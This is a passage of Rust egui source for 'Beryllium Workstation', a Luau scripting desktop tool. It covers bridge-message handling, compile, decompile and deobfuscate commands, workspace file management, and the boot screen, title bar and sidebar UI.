                            let ack = [2_u8]; // BE_OP_HELLO_ACK
                            let ack_hdr = CompactHeader {
                                channel: 0,
                                ..CompactHeader::default()
                            };
                            let _ = self.bridge_hub.send_bytes_ex(id, ack_hdr, &ack);
                            self.push_term(
                                TermKind::Success,
                                format!("[PLUG #{}] Studio/Bridge handshake complete (HELLO_ACK sent).", id.0),
                            );
                        } else if bytes.first() == Some(&4) {
                            self.push_term(
                                TermKind::InfoPrint,
                                format!("[PLUG #{}] PONG", id.0),
                            );
                        }
                    }
                    1 => {
                        // BE_CH_EXECUTE ack/status
                        let msg = String::from_utf8_lossy(bytes);
                        self.push_term(TermKind::Success, format!("[STUDIO] {msg}"));
                    }
                    2 => {
                        // BE_CH_CONSOLE
                        let msg = String::from_utf8_lossy(bytes);
                        let kind = match frame.header.meta {
                            1 => TermKind::Warning,
                            2 => TermKind::Error,
                            _ => TermKind::InfoPrint,
                        };
                        self.push_term(kind, format!("[STUDIO] {msg}"));
                    }
                    3 => {
                        // BE_CH_DEBUGGER
                        if let Ok(snap) = DebuggerSnapshot::from_wire_bytes(bytes) {
                            self.push_term(
                                TermKind::InfoPrint,
                                format!(
                                    "[DEBUGGER] State={:?} Line={:?} Stack={}",
                                    snap.state,
                                    snap.active_line,
                                    snap.call_stack.len()
                                ),
                            );
                        }
                    }
                    4 => {
                        // BE_CH_REMOTE_SPY
                        if let Ok(rec) = RemoteCallRecord::from_wire_bytes(bytes) {
                            self.push_term(
                                TermKind::InfoPrint,
                                format!(
                                    "[REMOTE SPY #{}] {} -> {} ({} arg(s))",
                                    rec.seq,
                                    rec.kind.label(),
                                    rec.remote_path,
                                    rec.args.len()
                                ),
                            );
                        }
                    }
                    5 => {
                        // BE_CH_GHOST_DIFF
                        if let Ok(diff) = GhostDiff::from_wire_bytes(bytes) {
                            self.push_term(
                                TermKind::InfoPrint,
                                format!(
                                    "[GHOST DIFF] +{} ~{} -{} | {} remotes | {} conns",
                                    diff.created_count,
                                    diff.modified_count,
                                    diff.deleted_count,
                                    diff.remote_calls.len(),
                                    diff.spawned_connections.len()
                                ),
                            );
                        }
                    }
                    _ => {
                        let preview = match std::str::from_utf8(bytes) {
                            Ok(s)
                                if s.chars()
                                    .all(|c| !c.is_control() || c == '\n' || c == '\t') =>
                            {
                                let clipped: String = s.chars().take(64).collect();
                                format!("\"{clipped}\"")
                            }
                            _ => format!("{} byte(s)", bytes.len()),
                        };
                        self.push_term(
                            TermKind::InfoPrint,
                            format!(
                                "[PLUG #{} RX ch={} meta={}] {}",
                                id.0, frame.header.channel, frame.header.meta, preview
                            ),
                        );
                    }
                }
            }
        }

        if !self.bridge_plugs.is_empty() {
            ctx.request_repaint_after(Duration::from_millis(50));
        }
    }

    fn trigger_sunc_sample(&mut self) {
        if self.worker_busy {
            return;
        }
        self.worker_busy = true;
        let _ = self
            .cmd_tx
            .send(WorkerCmd::ExecuteSuncSample(SUNC_DEMO_SAMPLE.to_owned()));
    }

    fn trigger_sunc(&mut self) {
        if self.worker_busy {
            return;
        }
        self.worker_busy = true;
        let _ = self.cmd_tx.send(WorkerCmd::RunSuncBenchmark);
    }

    fn trigger_deobfuscate(&mut self) {
        if self.worker_busy {
            return;
        }
        self.worker_busy = true;
        let _ = self.cmd_tx.send(WorkerCmd::Deobfuscate {
            origin_title: self.active_title(),
            source: self.active_source(),
            run_honeypot: self.deobf_honeypot,
            opts: self.current_compile_options(),
        });
    }

    fn trigger_compile(&mut self) {
        if self.worker_busy {
            return;
        }
        self.worker_busy = true;
        let _ = self.cmd_tx.send(WorkerCmd::CompileOnly {
            source: self.active_source(),
            opts: self.current_compile_options(),
        });
    }

    fn trigger_compile_and_decompile(&mut self) {
        if self.worker_busy {
            return;
        }
        self.worker_busy = true;
        let _ = self.cmd_tx.send(WorkerCmd::CompileAndDecompile {
            source: self.active_source(),
            opts: self.current_compile_options(),
        });
    }

    fn save_tab_to_disk(&mut self, tab_idx: usize, announce: bool) {
        let ws_root = self.firewall.policy_snapshot().workspace_root;
        let Some(tab) = self.tabs.get_mut(tab_idx) else {
            return;
        };
        let safe_name = sanitize_script_filename(&tab.title);
        let _ = fs::create_dir_all(&ws_root);
        let path = ws_root.join(&safe_name);
        match fs::write(&path, tab.source.as_bytes()) {
            Ok(()) => {
                tab.dirty = false;
                let title = tab.title.clone();
                self.workspace_files = scan_workspace_scripts(&ws_root);
                self.last_saved_status = format!("Saved ({safe_name})");
                if announce {
                    self.push_term(
                        TermKind::Success,
                        format!("[OK] Saved '{title}' to {}", path.display()),
                    );
                }
            }
            Err(e) => {
                self.last_saved_status = "Save Error".to_owned();
                self.push_term(TermKind::Error, format!("[ERR] Save failed: {e}"));
            }
        }
    }

    fn delete_script_from_workspace(&mut self, filename: &str) {
        let Some(clean_name) = safe_workspace_child_name(filename) else {
            self.push_term(
                TermKind::Error,
                "[ERR] Rejected unsafe workspace filename.",
            );
            return;
        };
        let ws_root = self.firewall.policy_snapshot().workspace_root;
        let path = ws_root.join(clean_name);
        match fs::remove_file(&path) {
            Ok(()) => {
                self.workspace_files = scan_workspace_scripts(&ws_root);
                self.push_term(TermKind::Success, format!("[OK] Deleted {}", path.display()));
            }
            Err(e) => {
                self.push_term(TermKind::Error, format!("[ERR] Delete failed: {e}"));
            }
        }
    }

    fn open_script_from_workspace(&mut self, filename: &str) {
        let Some(clean_name) = safe_workspace_child_name(filename) else {
            self.push_term(
                TermKind::Error,
                "[ERR] Rejected unsafe workspace filename.",
            );
            return;
        };
        let ws_root = self.firewall.policy_snapshot().workspace_root;
        let path = ws_root.join(clean_name);
        match fs::read_to_string(&path) {
            Ok(content) => {
                if let Some(existing) = self.tabs.iter().position(|t| t.title == clean_name) {
                    self.active_script_tab = existing;
                } else {
                    self.tabs.push(ScriptTab::new(clean_name, content));
                    self.active_script_tab = self.tabs.len() - 1;
                }
                self.switch_nav(NavTab::Editor);
                let _ = self
                    .cmd_tx
                    .send(WorkerCmd::AnalyzeSource(self.active_source()));
                self.push_term(TermKind::Success, format!("[OK] Opened {}", path.display()));
            }
            Err(e) => {
                self.push_term(TermKind::Error, format!("[ERR] Open failed: {e}"));
            }
        }
    }

    fn tick_auto_save(&mut self, ctx: &egui::Context) {
        if !self.auto_save {
            return;
        }
        let is_dirty = self
            .tabs
            .get(self.active_script_tab)
            .is_some_and(|t| t.dirty);
        if !is_dirty {
            return;
        }
        if let Some(last) = self.last_edit_at {
            let elapsed = last.elapsed();
            if elapsed >= Duration::from_millis(AUTO_SAVE_DEBOUNCE_MS) {
                self.save_tab_to_disk(self.active_script_tab, false);
                self.last_edit_at = None;
            } else {
                self.last_saved_status = "Editing (Auto-Save pending)...".to_owned();
                ctx.request_repaint_after(Duration::from_millis(250));
            }
        }
    }

    fn switch_nav(&mut self, tab: NavTab) {
        if self.active_nav != tab {
            self.active_nav = tab;
            self.tab_switched_at = Instant::now();
        }
    }

    fn replay_boot_animation(&mut self) {
        self.boot_started = Instant::now();
        self.boot_complete = false;
        self.main_entered_at = None;
    }

    fn begin_smooth_exit(&mut self) {
        if self.auto_save {
            for idx in 0..self.tabs.len() {
                if self.tabs[idx].dirty {
                    self.save_tab_to_disk(idx, false);
                }
            }
        }
        if self.exiting_started.is_none() {
            self.exiting_started = Some(Instant::now());
        }
    }

    fn current_window_opacity(&self, ctx: &egui::Context) -> f32 {
        let mut op = 1.0_f32;
        if let Some(entered) = self.main_entered_at {
            let t = (entered.elapsed().as_secs_f32() / INTRO_FADE_SECS).clamp(0.0, 1.0);
            if t < 1.0 {
                ctx.request_repaint();
            }
            op *= 1.0 - (1.0 - t).powi(3);
        }
        if let Some(exiting) = self.exiting_started {
            let t = (exiting.elapsed().as_secs_f32() / EXIT_FADE_SECS).clamp(0.0, 1.0);
            if t >= 1.0 {
                ctx.send_viewport_cmd(ViewportCommand::Close);
            } else {
                ctx.request_repaint();
            }
            op *= (1.0 - t).powi(2);
        }
        op.clamp(0.0, 1.0)
    }

    fn update_parallax_and_telemetry(&mut self, ctx: &egui::Context) {
        let now = Instant::now();
        let dt = (now - self.last_frame_instant)
            .as_secs_f32()
            .clamp(0.0001, 0.1);
        self.last_frame_instant = now;
        self.frame_ms_smoothed = self.frame_ms_smoothed * 0.9 + (dt * 1000.0) * 0.1;

        if !self.parallax_enabled {
            self.parallax_current = Vec2::ZERO;
            return;
        }

        let target = ctx
            .input(|i| i.pointer.hover_pos())
            .map_or(Vec2::ZERO, |pos| {
                let rect = ctx.content_rect();
                if rect.width() > 1.0 && rect.height() > 1.0 {
                    Vec2::new(
                        ((pos.x - rect.center().x) / (rect.width() * 0.5)).clamp(-1.0, 1.0),
                        ((pos.y - rect.center().y) / (rect.height() * 0.5)).clamp(-1.0, 1.0),
                    )
                } else {
                    Vec2::ZERO
                }
            });

        let delta = target - self.parallax_current;
        if delta.length() > 0.002 {
            let alpha = (dt * 7.5).clamp(0.05, 0.45);
            self.parallax_current += delta * alpha;
            ctx.request_repaint();
        } else {
            self.parallax_current = target;
        }
    }

    fn render_boot_screen(&self, ui: &mut egui::Ui, elapsed: f32) {
        let progress = (elapsed / BOOT_DURATION_SECS).clamp(0.0, 1.0);
        let fade_in = (elapsed / 0.30).clamp(0.0, 1.0);
        let fade_out = ((BOOT_DURATION_SECS - elapsed) / 0.30).clamp(0.0, 1.0);
        let alpha_scale = fade_in * fade_out;

        let full_rect = ui.max_rect();
        let drift = Vec2::new((elapsed * 0.9).sin() * 0.35, (elapsed * 0.7).cos() * 0.35);
        theme::paint_parallax_glass_backdrop(
            &ui.ctx().layer_painter(LayerId::background()),
            full_rect,
            drift,
            &self.theme,
            alpha_scale,
        );

        let painter = ui.painter();
        let center = full_rect.center();

        let scale = 0.95 + 0.05 * (1.0 - (1.0 - fade_in).powi(3));
        let card_rect = Rect::from_center_size(center, Vec2::new(450.0, 410.0) * scale);
        #[allow(clippy::cast_possible_truncation, clippy::cast_sign_loss)]
        let card_alpha = (196.0 * alpha_scale) as u8;
        painter.rect_filled(
            card_rect,
            CornerRadius::same(16),
            Color32::from_rgba_unmultiplied(13, 14, 17, card_alpha),
        );
        #[allow(clippy::cast_possible_truncation, clippy::cast_sign_loss)]
        let border_alpha = (32.0 * alpha_scale) as u8;
        painter.rect_stroke(
            card_rect,
            CornerRadius::same(16),
            Stroke::new(
                1.0,
                Color32::from_rgba_unmultiplied(255, 255, 255, border_alpha),
            ),
            StrokeKind::Inside,
        );
        theme::paint_liquid_glass_chrome(painter, card_rect, CornerRadius::same(16), &self.theme);

        let atom_center = Pos2::new(center.x, center.y - 68.0);
        let eased_spin = progress * TAU * 2.2 + (progress * TAU).sin() * 0.18;
        theme::paint_be_atom(
            painter,
            atom_center,
            70.0 * scale,
            eased_spin,
            &self.theme,
            Some(progress),
        );

        painter.text(
            Pos2::new(center.x, center.y + 24.0),
            Align2::CENTER_CENTER,
            "BERYLLIUM WORKSTATION",
            FontId::new(15.5, FontFamily::Proportional),
            self.theme.text_primary,
        );
        painter.text(
            Pos2::new(center.x, center.y + 42.0),
            Align2::CENTER_CENTER,
            "Initializing Luau Engine, Kernel Isolation & Capability Firewall...",
            FontId::new(11.5, FontFamily::Proportional),
            self.theme.text_muted,
        );

        let utilities = [
            (0.15_f32, "e1  Luau Streaming Compiler & LZ4/Zstd"),
            (0.40_f32, "e2  CFG/SSA LBC v14 Bytecode Decompiler"),
            (0.68_f32, "e3  Isolated mlua Sandbox & Kernel Probe"),
            (0.92_f32, "e4  Dual-Stage Deobfuscator & Firewall"),
        ];

        let mut y = center.y + 72.0;
        for (thresh, label) in utilities {
            let ready = progress >= thresh;
            let status_txt = if ready { "[READY]" } else { "[LOAD ]" };
            let col = if ready {
                self.theme.term_success
            } else {
                self.theme.text_muted
            };
            painter.text(
                Pos2::new(center.x - 154.0, y),
                Align2::LEFT_CENTER,
                format!("{status_txt}  {label}"),
                FontId::new(11.5, FontFamily::Monospace),
                col,
            );
            y += 20.0;
        }

        let bar_rect =
            Rect::from_center_size(Pos2::new(center.x, center.y + 168.0), Vec2::new(310.0, 5.0));
        painter.rect_filled(
            bar_rect,
            CornerRadius::same(3),
            Color32::from_rgb(22, 24, 28),
        );
        let smooth_p = 1.0 - (1.0 - progress).powi(2);
        let fill_rect = Rect::from_min_size(
            bar_rect.min,
            Vec2::new(bar_rect.width() * smooth_p, bar_rect.height()),
        );
        painter.rect_filled(fill_rect, CornerRadius::same(3), self.theme.term_success);

        ui.ctx().request_repaint();
    }

    fn render_titlebar(&mut self, ui: &mut egui::Ui) {
        #[allow(clippy::cast_possible_truncation)]
        let orbit_t = ui.input(|i| i.time) as f32 * 1.55;
        ui.ctx().request_repaint_after(Duration::from_millis(33));

        let resp = egui::Panel::top("beryllium_titlebar")
            .frame(
                Frame::NONE
                    .fill(Color32::from_rgba_unmultiplied(12, 13, 16, 236))
                    .inner_margin(Margin::symmetric(14, 7))
                    .stroke(Stroke::new(1.0, self.theme.specular_border)),
            )
            .show(ui, |ui| {
                let drag_resp = ui.interact(
                    ui.max_rect(),
                    egui::Id::unique("titlebar_drag"),
                    Sense::drag(),
                );
                if drag_resp.drag_started() {
                    ui.ctx().send_viewport_cmd(ViewportCommand::StartDrag);
                }

                ui.horizontal(|ui| {
                    let (icon_rect, _) = ui.allocate_exact_size(Vec2::splat(28.0), Sense::hover());
                    theme::paint_be_atom(
                        ui.painter(),
                        icon_rect.center(),
                        13.5,
                        orbit_t,
                        &self.theme,
                        None,
                    );
                    ui.add_space(4.0);
                    ui.label(
                        RichText::new("Beryllium")
                            .strong()
                            .size(14.5)
                            .color(self.theme.text_primary),
                    );

                    ui.add_space(14.0);

                    for tab in NavTab::TOP_ICONS {
                        let (icon, label, tip) = tab.icon_and_label();
                        let active = self.active_nav == tab;
                        if theme::icon_button(
                            ui,
                            &self.theme,
                            icon,
                            None,
                            &format!("{label} — {tip}"),
                            active,
                        )
                        .clicked()
                        {
                            self.switch_nav(tab);
                        }
                    }

                    ui.separator();

                    egui::ComboBox::from_id_salt("top_datamodel_ctx")
                        .width(120.0)
                        .selected_text(
                            RichText::new(self.context.label())
                                .size(11.5)
                                .color(self.theme.term_success),
                        )
                        .show_ui(ui, |ui| {
                            for ctx_opt in [
                                DataModelContext::OfflineSandbox,
                                DataModelContext::PlaytestClient,
                                DataModelContext::PlaytestServer,
                                DataModelContext::EditModeLocked,
                            ] {
                                ui.selectable_value(&mut self.context, ctx_opt, ctx_opt.label());
                            }
                        });

                    egui::ComboBox::from_id_salt("top_opt_lvl")
                        .width(42.0)
                        .selected_text(RichText::new(format!("O{}", self.opt_level)).size(11.5))
                        .show_ui(ui, |ui| {
                            ui.selectable_value(&mut self.opt_level, 0, "O0 (Debug)");
                            ui.selectable_value(&mut self.opt_level, 1, "O1 (Balanced)");
                            ui.selectable_value(&mut self.opt_level, 2, "O2 (Fast)");
                        });

                    egui::ComboBox::from_id_salt("top_codec")
                        .width(66.0)
                        .selected_text(RichText::new(self.codec.label_short()).size(11.5))
                        .show_ui(ui, |ui| {
                            ui.selectable_value(
                                &mut self.codec,
                                TransportCodec::Auto,
                                TransportCodec::Auto.label(),
                            );
                            ui.selectable_value(
                                &mut self.codec,
                                TransportCodec::Lz4,
                                TransportCodec::Lz4.label(),
                            );
                            ui.selectable_value(
                                &mut self.codec,
                                TransportCodec::Zstd(5),
                                TransportCodec::Zstd(5).label(),
                            );
                        });

                    theme::liquid_switch(
                        ui,
                        &self.theme,
                        "top_autosave",
                        "AutoSave",
                        &mut self.auto_save,
                        "Automatically save edited scripts to workspace after 1.5s",
                    );
                    theme::liquid_switch(
                        ui,
                        &self.theme,
                        "top_wrap",
                        "Wrap",
                        &mut self.word_wrap,
                        "Toggle editor word wrapping",
                    );
                    theme::liquid_switch(
                        ui,
                        &self.theme,
                        "top_map",
                        "Map",
                        &mut self.show_minimap,
                        "Toggle right-side code minimap",
                    );
                    theme::liquid_switch(
                        ui,
                        &self.theme,
                        "top_debug",
                        "Debug",
                        &mut self.debug_mode,
                        "Toggle UI Diagnostics overlay",
                    );

                    ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                        if theme::icon_button(
                            ui,
                            &self.theme,
                            VectorIcon::Close,
                            None,
                            "Close Beryllium",
                            false,

                            
                        )
                        .clicked()
                        {
                            self.begin_smooth_exit();
                        }

                        ui.separator();

                        let any_connected = self.bridge_plugs.iter().any(|(id, _)| {
                            self.bridge_hub
                                .plug_stats(*id)
                                .is_some_and(|s| s.connected)
                        });
                        let bridge_pill_text = if any_connected {
                            "Bridge: Live".to_owned()
                        } else if !self.bridge_plugs.is_empty() {
                            format!("Plugs: {}", self.bridge_plugs.len())
                        } else {
                            "Bridge".to_owned()
                        };
                        if theme::icon_button(
                            ui,
                            &self.theme,
                            VectorIcon::Link,
                            Some(&bridge_pill_text),
                            "Open Studio Bridge & Tier 1-3 Trust Inspector",
                            self.active_nav == NavTab::BridgeInspector || any_connected,
                        )
                        .clicked()
                        {
                            self.switch_nav(NavTab::BridgeInspector);
                        }

                        if theme::icon_button(
                            ui,
                            &self.theme,
                            VectorIcon::Shield,
                            Some("GPL-3.0 · getBe.org"),
                            &format!(
                                "Official GPL-3.0 Build · getBe.org · Self SHA-256: {} (click to copy)",
                                self.self_hash_short
                            ),
                            false,
                        )
                        .clicked()
                        {
                            ui.ctx().copy_text(format!(
                                "Beryllium Official GPL-3.0 · getBe.org · sha256:{}",
                                self.self_hash_short
                            ));
                            self.push_term(
                                TermKind::Success,
                                format!(
                                    "[OK] Copied getBe.org provenance tag (sha256:{}).",
                                    self.self_hash_short
                                ),
                            );
                        }
                        if theme::icon_button(
                            ui,
                            &self.theme,
                            VectorIcon::Maximize,
                            None,
                            "Maximize / Restore",
                            false,
                        )
                        .clicked()
                        {
                            let is_max = ui.input(|i| i.viewport().maximized.unwrap_or(false));
                            ui.ctx()
                                .send_viewport_cmd(ViewportCommand::Maximized(!is_max));
                        }
                        if theme::icon_button(
                            ui,
                            &self.theme,
                            VectorIcon::Minimize,
                            None,
                            "Minimize",
                            false,
                        )
                        .clicked()
                        {
                            ui.ctx().send_viewport_cmd(ViewportCommand::Minimized(true));
                        }

                        
                    });
                });
            });

        theme::paint_liquid_glass_chrome(
            ui.painter(),
            resp.response.rect,
            CornerRadius::ZERO,
            &self.theme,
        );
    }

    #[allow(clippy::too_many_lines)]
    fn render_sidebar(&mut self, ui: &mut egui::Ui) {
        if self.sidebar_collapsed {
            egui::Panel::left("explorer_sidebar_collapsed")
                .resizable(false)
                .exact_size(42.0)
                .frame(
                    Frame::NONE
                        .fill(Color32::from_rgba_unmultiplied(13, 14, 17, 224))
                        .inner_margin(Margin::symmetric(6, 10))
                        .stroke(Stroke::new(1.0, self.theme.specular_border)),
                )
                .show(ui, |ui| {
                    if theme::icon_button(
                        ui,
                        &self.theme,
                        VectorIcon::Sidebar,
                        None,
                        "Expand Explorer & Runtime Info",
                        false,
                    )
                    .clicked()
                    {
                        self.sidebar_collapsed = false;
                    }
                });
            return;
        }

        let resp = egui::Panel::left("explorer_sidebar")
            .resizable(true)
            .default_size(236.0)
            .min_size(185.0)
            .max_size(400.0)
            .frame(
                Frame::NONE
                    .fill(Color32::from_rgba_unmultiplied(13, 14, 17, 224))
                    .inner_margin(Margin::symmetric(12, 12))
                    .stroke(Stroke::new(1.0, self.theme.specular_border)),
            )
            .show(ui, |ui| {
                ui.horizontal(|ui| {
                    ui.label(
                        RichText::new("Explorer")
                            .strong()
                            .size(16.0)
                            .color(self.theme.text_primary),
                    );
                    ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                        if theme::icon_button(
                            ui,
                            &self.theme,
                            VectorIcon::Sidebar,
                            None,
                            "Collapse Explorer sidebar",
                            false,
                        )
                        .clicked()
                        {
                            self.sidebar_collapsed = true;
                        }
                    });
                });

                ui.add_space(6.0);

                Frame::NONE
                    .fill(Color32::from_rgba_unmultiplied(20, 22, 27, 230))
                    .stroke(Stroke::new(1.0, self.theme.specular_border))
                    .corner_radius(CornerRadius::same(8))
                    .inner_margin(Margin::symmetric(8, 5))
                    .show(ui, |ui| {
                        ui.horizontal(|ui| {
                            let (r, _) = ui.allocate_exact_size(Vec2::splat(14.0), Sense::hover());
                            theme::paint_vector_icon(
                                ui.painter(),
                                r.center(),
                                13.0,
                                VectorIcon::Search,
                                self.theme.text_muted,
                            );
                            ui.add(
                                TextEdit::singleline(&mut self.explorer_search)
                                    .frame(Frame::NONE)
                                    .font(FontId::new(12.0, FontFamily::Proportional))
                                    .hint_text("Search files...")
                                    .desired_width(f32::INFINITY),
                            );
                        });
                    });

                ui.add_space(8.0);

                ScrollArea::vertical()
                    .id_salt("explorer_scroll")
                    .max_height((ui.available_height() - 40.0).max(140.0))
                    .auto_shrink([false, false])
                    .show(ui, |ui| {
                        if ui
                            .horizontal(|ui| {
                                let chev = if self.scripts_folder_open {
                                    VectorIcon::ChevronDown
                                } else {
                                    VectorIcon::ChevronUp
                                };
                                let (cr, _) =
                                    ui.allocate_exact_size(Vec2::splat(12.0), Sense::hover());
                                theme::paint_vector_icon(
                                    ui.painter(),
                                    cr.center(),
                                    11.0,
                                    chev,
                                    self.theme.text_muted,
                                );
                                let (fr, _) =
                                    ui.allocate_exact_size(Vec2::splat(14.0), Sense::hover());
                                theme::paint_vector_icon(
                                    ui.painter(),
                                    fr.center(),
                                    13.0,
                                    VectorIcon::Folder,
                                    self.theme.text_primary,
                                );
                                ui.add(
                                    egui::Button::new(
                                        RichText::new("Scripts")
                                            .strong()
                                            .size(12.5)
                                            .color(self.theme.text_primary),
                                    )
                                    .frame(false),
                                )
                            })
                            .inner
                            .clicked()
                        {
                            self.scripts_folder_open = !self.scripts_folder_open;
                        }

                        if self.scripts_folder_open {
                            let q = self.explorer_search.to_ascii_lowercase();
                            let mut to_open: Option<String> = None;
                            let mut to_delete: Option<String> = None;

                            if self.workspace_files.is_empty() {
                                ui.label(
                                    RichText::new("    (no saved scripts yet)")
                                        .size(11.0)
                                        .color(self.theme.text_muted),
                                );
                            } else {
                                for fname in &self.workspace_files {
                                    if !q.is_empty() && !fname.to_ascii_lowercase().contains(&q) {
                                        continue;
                                    }
                                    ui.horizontal(|ui| {
                                        ui.add_space(16.0);
                                        if ui
                                            .add(
                                                egui::Label::new(
                                                    RichText::new(fname)
                                                        .size(11.5)
                                                        .color(self.theme.text_primary),
                                                )
                                                .truncate()
                                                .sense(Sense::click()),
                                            )
                                            .on_hover_text(format!("Open workspace/{fname}"))
                                            .clicked()
                                        {
                                            to_open = Some(fname.clone());
                                        }
                                        ui.with_layout(
                                            Layout::right_to_left(Align::Center),
                                            |ui| {
                                                if theme::icon_button(
                                                    ui,
                                                    &self.theme,
                                                    VectorIcon::Trash,
                                                    None,
                                                    &format!("Delete workspace/{fname}"),
                                                    false,
                                                )
                                                .clicked()
                                                {
                                                    to_delete = Some(fname.clone());
                                                }
                                            },
                                        );
                                    });
                                }
                            }

                            if let Some(f) = to_open {
                                self.open_script_from_workspace(&f);
                            }
                            if let Some(f) = to_delete {
                                self.delete_script_from_workspace(&f);
                            }
                        }

                        ui.add_space(4.0);

                        if ui
                            .horizontal(|ui| {
                                let chev = if self.autoexec_folder_open {
                                    VectorIcon::ChevronDown
                                } else {
                                    VectorIcon::ChevronUp
                                };
                                let (cr, _) =
                                    ui.allocate_exact_size(Vec2::splat(12.0), Sense::hover());
                                theme::paint_vector_icon(
                                    ui.painter(),
                                    cr.center(),
                                    11.0,
                                    chev,
                                    self.theme.text_muted,
                                );
                                let (fr, _) =
                                    ui.allocate_exact_size(Vec2::splat(14.0), Sense::hover());
                                theme::paint_vector_icon(
                                    ui.painter(),
                                    fr.center(),
                                    13.0,
                                    VectorIcon::Folder,
                                    self.theme.text_primary,
                                );
                                ui.add(
                                    egui::Button::new(
                                        RichText::new("AutoExec")
                                            .strong()
                                            .size(12.5)
                                            .color(self.theme.text_primary),
                                    )
                                    .frame(false),
                                )
                            })
                            .inner
                            .clicked()
                        {
                            self.autoexec_folder_open = !self.autoexec_folder_open;
                        }

                        if self.autoexec_folder_open {
                            ui.label(
                                RichText::new("     (sandbox isolated · inactive)")
                                    .size(11.0)
                                    .color(self.theme.text_muted),
                            );
                        }

                        ui.add_space(12.0);
                        ui.separator();
                        ui.add_space(8.0);

                        ui.label(
                            RichText::new("RUNTIME INFO")
                                .size(10.5)
                                .strong()
                                .color(self.theme.text_muted),
                        );
                        ui.add_space(6.0);

                        Frame::NONE
                            .fill(Color32::from_rgba_unmultiplied(15, 16, 20, 225))
                            .stroke(Stroke::new(1.0, self.theme.specular_border))
                            .corner_radius(CornerRadius::same(8))
                            .inner_margin(Margin::same(10))
                            .show(ui, |ui| {
                                ui.set_width(ui.available_width());
                                let sunc_txt = self.last_sunc.as_ref().map_or_else(
                                    || "Pending...".to_owned(),
                                    |r| format!("{:.1}% ({}/{})", r.score_pct, r.passed, r.total),
                                );
                                let kernel_txt = self.last_kernel.as_ref().map_or_else(
                                    || "Probing...".to_owned(),
                                    |k| {
                                        let enforced = k
                                            .checks
                                            .iter()
                                            .filter(|c| c.status == KernelLayerStatus::Enforced)
                                            .count();
                                        format!(
                                            "{}/{} ({} us)",
                                            enforced,
                                            k.checks.len(),
                                            k.probe_micros
                                        )
                                    },
                                );
                                let kernel_col = self.last_kernel.as_ref().map_or(
                                    self.theme.text_muted,
                                    |k| {
                                        if k.is_fully_capable() {
                                            self.theme.term_success
                                        } else if k
                                            .checks
                                            .iter()
                                            .any(|c| c.status == KernelLayerStatus::Failed)
                                        {
                                            self.theme.term_error
                                        } else {
                                            self.theme.term_warning
                                        }
                                    },
                                );
                                let fw_txt = self.last_fw_selftest.as_ref().map_or_else(
                                    || "Pending...".to_owned(),
                                    |r| format!("{}/{} blocked", r.passed, r.total),
                                );
                                let fw_col = self.last_fw_selftest.as_ref().map_or(
                                    self.theme.text_muted,
                                    |r| {
                                        if r.passed == r.total {
                                            self.theme.term_success
                                        } else {
                                            self.theme.term_error
                                        }
                                    },
                                );
                                let comp_txt = self.last_compile.as_ref().map_or_else(
                                    || "—".to_owned(),
                                    |c| {
                                        format!(
                                            "{} us · {:.1}% {}",
                                            c.compile_micros,
                                            c.payload.ratio_pct(),
                                            c.payload.codec.tag()
                                        )
                                    },
                                );
                                let dec_txt = self.last_decompile.as_ref().map_or_else(
                                    || "—".to_owned(),
                                    |d| format!("{} us · {}p", d.elapsed_micros, d.proto_count),
                                );
                                let deobf_txt = self.last_deobf.as_ref().map_or_else(
                                    || "—".to_owned(),
                                    |d| format!("{} ({}/100)", d.verdict.label(), d.risk_score),
                                );
                                let fps = (1000.0 / self.frame_ms_smoothed.max(0.1)).min(999.0);

                                egui::Grid::new("runtime_info_grid")
                                    .num_columns(2)
                                    .spacing([10.0, 5.0])
                                    .show(ui, |ui| {
                                        info_grid_row(
                                            ui,
                                            &self.theme,
                                            "Context",
                                            self.context.label(),
                                            self.theme.term_success,
                                        );
                                        info_grid_row(
                                            ui,
                                            &self.theme,
                                            "Kernel",
                                            &kernel_txt,
                                            kernel_col,
                                        );
                                        info_grid_row(
                                            ui,
                                            &self.theme,
                                            "Firewall",
                                            &fw_txt,
                                            fw_col,
                                        );
                                        info_grid_row(
                                            ui,
                                            &self.theme,
                                            "sUNC",
                                            &sunc_txt,
                                            if self
                                                .last_sunc
                                                .as_ref()
                                                .is_some_and(|r| r.passed == r.total)
                                            {
                                                self.theme.term_success
                                            } else {
                                                self.theme.term_warning
                                            },
                                        );
                                        info_grid_row(
                                            ui,
                                            &self.theme,
                                            "VM Cap",
                                            "64 MB · 500 ms",
                                            self.theme.text_primary,
                                        );
                                        info_grid_row(
                                            ui,
                                            &self.theme,
                                            "Compile",
                                            &comp_txt,
                                            self.theme.text_primary,
                                        );
                                        info_grid_row(
                                            ui,
                                            &self.theme,
                                            "Decomp",
                                            &dec_txt,
                                            self.theme.text_primary,
                                        );
                                        info_grid_row(
                                            ui,
                                            &self.theme,
                                            "Audit",
                                            &deobf_txt,
                                            self.theme.text_primary,
                                        );
                                        info_grid_row(
                                            ui,
                                            &self.theme,
                                            "AST",
                                            &format!(
                                                "{}E · {}W · {}P",
                                                self.last_analysis.error_count,
                                                self.last_analysis.warning_count,
                                                self.last_analysis.perf_count
                                            ),
                                            if self.last_analysis.error_count > 0 {
                                                self.theme.term_error
                                            } else if self.last_analysis.warning_count > 0 {
                                                self.theme.term_warning
                                            } else {
                                                self.theme.term_success
                                            },
                                        );
                                        info_grid_row(
                                            ui,
                                            &self.theme,
                                            "Render",
                                            &format!(
                                                "{fps:.0} FPS ({:.1} ms)",
                                                self.frame_ms_smoothed
                                            ),
                                            self.theme.text_muted,
                                        );
                                        info_grid_row(
                                            ui,
                                            &self.theme,
                                            "Build",
                                            &format!("GPL-3.0 · {}", self.self_hash_short),
                                            self.theme.text_muted,
                                        );
                                    });
                            });

                        ui.add_space(8.0);
                        ui.horizontal_wrapped(|ui| {
                            if theme::icon_button(
                                ui,
                                &self.theme,
                                VectorIcon::Link,
                                Some("Bridge"),
                                "Open Studio Bridge & Tiered Trust Inspector",
                                self.active_nav == NavTab::BridgeInspector,
                            )
                            .clicked()
                            {
                                self.switch_nav(NavTab::BridgeInspector);
                            }
                            if theme::icon_button(
                                ui,
                                &self.theme,
                                VectorIcon::Shield,
                                Some("Firewall"),
                                "Open Kernel Isolation & Capability Firewall Console",
                                self.active_nav == NavTab::KernelFirewall,
                            )
                            .clicked()
                            {
                                self.switch_nav(NavTab::KernelFirewall);
                            }
                        });
                    });

                ui.with_layout(Layout::bottom_up(Align::LEFT), |ui| {
                    if theme::icon_button(
                        ui,
                        &self.theme,
                        VectorIcon::Gear,
                        Some("Options"),
                        "Open Theme, Glass Opacity & UI Debugger options",
                        self.active_nav == NavTab::Settings,
                    )
